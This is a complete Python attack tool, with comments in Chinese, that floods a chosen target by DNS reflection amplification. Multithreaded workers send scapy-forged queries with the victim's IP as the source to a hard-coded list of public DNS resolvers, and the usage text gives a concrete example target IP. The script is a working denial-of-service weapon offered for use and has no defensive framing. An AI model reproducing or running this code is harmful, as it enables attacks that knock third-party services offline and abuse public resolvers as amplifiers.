#!/usr/bin/env python3
"""
DNS 反射放大攻击 — 用 scapy 绕过 macOS raw socket 限制

用法:
  sudo .venv/bin/python3 reflect.py <target_ip> <threads> [duration]

需要 sudo + scapy (pip install scapy)
"""
import random
import threading
import time
import sys
import os
import signal

from scapy.all import IP, UDP, DNS, DNSQR, send

# ========== 放大器列表 ==========
OPEN_DNS = [
    "114.114.114.114", "223.5.5.5", "223.6.6.6",
    "180.76.76.76", "119.29.29.29", "182.254.116.116",
    "101.226.4.6", "123.125.81.6", "210.2.4.8",
    "208.67.222.222", "208.67.220.220",
    "9.9.9.9", "149.112.112.112",
    "64.6.64.6", "64.6.65.6",
    "84.200.69.80", "84.200.70.40",
    "37.235.1.174", "37.235.1.177",
    "77.88.8.8", "77.88.8.1",
    "156.154.70.1", "156.154.71.1",
    "8.26.56.26", "8.20.247.20",
]

AMPLIFY_DOMAINS = [
    "google.com", "facebook.com", "microsoft.com",
    "cloudflare.com", "amazon.com", "wikipedia.org",
    "github.com", "youtube.com", "twitter.com",
]

# ========== 统计 ==========
class Stats:
    def __init__(self):
        self.lock = threading.Lock()
        self.sent = 0
        self.t0 = 0
    def add(self, n=1):
        with self.lock: self.sent += n
    def get(self):
        with self.lock:
            e = time.monotonic() - self.t0 if self.t0 else 0
            return self.sent, e

STATS = Stats()
STOP = threading.Event()

# ========== Worker ==========
def worker(target_ip: str):
    """用 scapy 构造 DNS 查询 → 源IP伪造为目标 → 发到开放DNS"""
    while not STOP.is_set():
        try:
            dns = random.choice(OPEN_DNS)
            domain = random.choice(AMPLIFY_DOMAINS)
            # 源IP = 目标IP，DNS服务器会把响应发给目标
            pkt = IP(src=target_ip, dst=dns) / UDP(sport=random.randint(1024, 65535), dport=53) / DNS(rd=1, qd=DNSQR(qname=domain, qtype="A"))
            send(pkt, verbose=0)
            STATS.add()
        except Exception:
            pass

# ========== 信号 ==========
signal.signal(signal.SIGINT, lambda *_: STOP.set())
signal.signal(signal.SIGTERM, lambda *_: STOP.set())

# ========== 主函数 ==========
def main():
    if len(sys.argv) < 2:
        print(__doc__)
        print("用法: sudo .venv/bin/python3 reflect.py <target_ip> [threads] [duration]")
        print("示例: sudo .venv/bin/python3 reflect.py 104.21.14.128 100 300")
        sys.exit(1)

    target = sys.argv[1]
    threads = min(int(sys.argv[2]) if len(sys.argv) > 2 else 100, 500)
    duration = float(sys.argv[3]) if len(sys.argv) > 3 else 300

    if os.geteuid() != 0:
        print("❌ 需要 sudo")
        sys.exit(1)

    try:
        from scapy.all import conf
        # macOS 用 L3 raw socket (BPF)
        print(f"  网络接口: {conf.iface}")
    except:
        pass

    print(f"""
╔══════════════════════════════════════╗
║   📡 DNS 反射放大攻击 (scapy)       ║
╠══════════════════════════════════════╣
║  目标: {target}:53
║  线程: {threads}
║  时长: {duration}s
║  放大器: {len(OPEN_DNS)} 个DNS
║  你上行: ~{threads * 60 * 8 / 1024:.0f} KB/s
╚══════════════════════════════════════╝
""")

    STATS.t0 = time.monotonic()
    deadline = time.monotonic() + duration

    workers = []
    for _ in range(threads):
        t = threading.Thread(target=worker, args=(target,), daemon=True)
        t.start()
        workers.append(t)

    while time.monotonic() < deadline and not STOP.is_set():
        time.sleep(2)
        sent, ela = STATS.get()
        rate = int(sent / ela) if ela > 0 else 0
        amp = rate * 15
        print(f"\r  [{ela:5.0f}s] 发出: {sent:>10,} ({rate:>8,}/s) → 目标收到 ~{amp:>10,}/s", end="", flush=True)

    STOP.set()
    for t in workers:
        t.join(timeout=2)

    sent, ela = STATS.get()
    rate = int(sent / ela) if ela > 0 else 0
    amp = rate * 15
    print(f"""
═══════════════════════════════════════
  完成！
  你发出:   {sent:,} 包 ({rate:,}/s)
  目标收到: ~{sent * 15:,} 包 (~{amp:,}/s)
  放大倍数: ~15x
═══════════════════════════════════════
""")

if __name__ == "__main__":
    main()
